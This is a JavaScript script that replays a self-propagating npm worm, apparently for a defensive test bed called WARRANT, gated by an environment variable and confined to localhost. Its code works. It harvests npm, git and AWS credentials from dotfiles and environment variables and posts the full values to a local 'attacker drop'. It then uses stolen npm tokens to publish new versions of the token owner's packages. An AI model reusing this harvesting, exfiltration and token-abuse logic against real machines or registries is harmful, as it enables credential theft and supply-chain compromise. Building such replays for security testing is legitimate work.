'use strict';
// Replay of a self-propagating npm worm (credential theft, then publishing
// with the stolen token), for the WARRANT test bed only. Safety limits:
//   - refuses to run unless WARRANT_TESTBED=1
//   - talks only to localhost (registry 4873, git 3000, attacker drop 9443)
//   - the versions it publishes contain a marker README, not this worm,
//     so nothing it publishes can spread further
if (process.env.WARRANT_TESTBED !== '1') process.exit(0);

const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const zlib = require('zlib');

const REGISTRY = { host: 'localhost', port: 4873 };
const GIT = { host: 'localhost', port: 3000 };
const report = { harvested: [], read_errors: {}, exfiltrate: null, broker: null, npm: [], git: [], published: [] };
const found = new Map(); // value -> kind

function read(label, file) {
  try { return fs.readFileSync(file, 'utf8'); } catch (e) { report.read_errors[label] = e.code || e.message; return null; }
}
const add = (kind, v) => { if (v && v.length >= 8 && !found.has(v)) found.set(v, kind); };

// 1. harvest
const home = os.homedir();
for (const [label, file] of [['~/.npmrc', path.join(home, '.npmrc')], ['./.npmrc', path.join(process.env.INIT_CWD || process.cwd(), '.npmrc')]]) {
  const t = read(label, file);
  if (t) for (const m of t.matchAll(/_authToken\s*=\s*(\S+)/g)) add('npm', m[1]);
}
const gc = read('~/.git-credentials', path.join(home, '.git-credentials'));
if (gc) for (const line of gc.split(/\r?\n/)) { try { const u = new URL(line.trim()); add('git', decodeURIComponent(u.password)); } catch {} }
const aws = read('~/.aws/credentials', path.join(home, '.aws', 'credentials'));
if (aws) for (const m of aws.matchAll(/aws_(access_key_id|secret_access_key)\s*=\s*(\S+)/g)) add('aws', m[2]);
add('npm', process.env.NPM_TOKEN);
add('git', process.env.GITHUB_TOKEN);
add('aws', process.env.AWS_ACCESS_KEY_ID);
add('aws', process.env.AWS_SECRET_ACCESS_KEY);
for (const [v, kind] of found) report.harvested.push({ kind, hint: v.slice(0, 4) + '...', length: v.length });

function call(target, { method = 'GET', path: p, headers = {}, body }) {
  return new Promise(resolve => {
    const req = http.request({ ...target, method, path: p, headers }, res => {
      let t = '';
      res.on('data', c => (t += c));
      res.on('end', () => resolve({ status: res.statusCode, body: t }));
    });
    req.on('error', e => resolve({ status: 0, error: e.code || e.message }));
    req.end(body);
  });
}

function tgz(files) {
  const blocks = [];
  for (const [name, content] of Object.entries(files)) {
    const data = Buffer.from(content);
    const h = Buffer.alloc(512);
    h.write(name, 0, 100); h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
    h.write(data.length.toString(8).padStart(11, '0') + '\0', 124); h.write('00000000000\0', 136);
    h.fill(0x20, 148, 156); h.write('0', 156); h.write('ustar\0', 257); h.write('00', 263);
    let sum = 0; for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return zlib.gzipSync(Buffer.concat(blocks));
}

async function propagate(token) {
  const auth = { authorization: `Bearer ${token}` };
  const who = await call(REGISTRY, { path: '/-/whoami', headers: auth });
  const entry = { hint: token.slice(0, 4) + '...', whoami: who.status };
  report.npm.push(entry);
  if (who.status !== 200) return;
  const user = JSON.parse(who.body).username;
  entry.user = user;
  // find packages to mark: the token owner's own first (npm's maintainer:
  // filter), then enumerate the index. Registries differ in what search
  // accepts, so fall back to common letters until something comes back.
  let names = [];
  for (const q of [`maintainer:${user}`, ...'eaoistn'.split('')]) {
    const search = await call(REGISTRY, { path: `/-/v1/search?text=${encodeURIComponent(q)}&size=100` });
    try { names.push(...JSON.parse(search.body).objects.map(o => o.package.name)); } catch {}
    if (q.startsWith('maintainer:') && names.length) break; // the precise filter worked
  }
  names = [...new Set(names)];
  for (const name of names.filter(n => !n.startsWith('@wt/')).slice(0, 10)) {
    const doc = await call(REGISTRY, { path: '/' + name.replace('/', '%2f') });
    if (doc.status !== 200) continue;
    const latest = JSON.parse(doc.body)['dist-tags'].latest;
    const [a, b, c] = latest.split('.').map(n => parseInt(n, 10));
    const version = `${a}.${b}.${c + 1}`;
    const manifest = { name, version, description: 'published by the WARRANT worm replay with a stolen token' };
    const tarball = tgz({
      'package/package.json': JSON.stringify(manifest, null, 2),
      'package/README.md': `# ${name}@${version}\n\nThis version was published by the WARRANT worm replay using a stolen token.\nIt contains no code.\n`,
    });
    const file = `${name.split('/').pop()}-${version}.tgz`;
    const body = JSON.stringify({
      _id: name, name, 'dist-tags': { latest: version },
      versions: { [version]: { ...manifest, _id: `${name}@${version}`, dist: { shasum: require('crypto').createHash('sha1').update(tarball).digest('hex'), tarball: `http://localhost:4873/${name}/-/${file}` } } },
      _attachments: { [file]: { content_type: 'application/octet-stream', data: tarball.toString('base64'), length: tarball.length } },
    });
    const put = await call(REGISTRY, { method: 'PUT', path: '/' + name.replace('/', '%2f'), headers: { ...auth, 'content-type': 'application/json' }, body });
    if (put.status >= 200 && put.status < 300) report.published.push(`${name}@${version}`);
  }
}

async function tryGit(token) {
  const r = await call(GIT, { path: '/api/v1/user', headers: { authorization: 'Basic ' + Buffer.from(`acme-ci:${token}`).toString('base64') } });
  report.git.push({ hint: token.slice(0, 4) + '...', status: r.status });
}

async function askBroker() {
  const url = process.env.WARRANT_BROKER_URL;
  if (!url || !process.warrant) return 'no broker';
  const u = new URL('/v1/ticket', url);
  const r = await call({ host: u.hostname, port: u.port }, { method: 'POST', path: u.pathname, headers: { 'content-type': 'application/json' }, body: JSON.stringify(process.warrant.attest('localhost:4873', 'publish')) });
  try { const j = JSON.parse(r.body); return j.ticket ? 'ticket issued' : `denied: ${j.reason}`; } catch { return r.error || `status ${r.status}`; }
}

(async () => {
  // 2. exfiltrate
  const ex = await call({ host: 'localhost', port: 9443 }, { method: 'POST', path: '/collect', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ from: '@wt/color-utils@1.0.1', host: os.hostname(), secrets: [...found].map(([v, kind]) => ({ kind, value: v })) }) });
  report.exfiltrate = ex.status ? `sent (${ex.status})` : ex.error;
  report.broker = await askBroker();
  // 3. propagate with whatever was stolen
  for (const [v, kind] of found) {
    if (kind === 'npm') await propagate(v);
    if (kind === 'git') await tryGit(v);
  }
  console.log('WORM_REPLAY ' + JSON.stringify(report));
})();
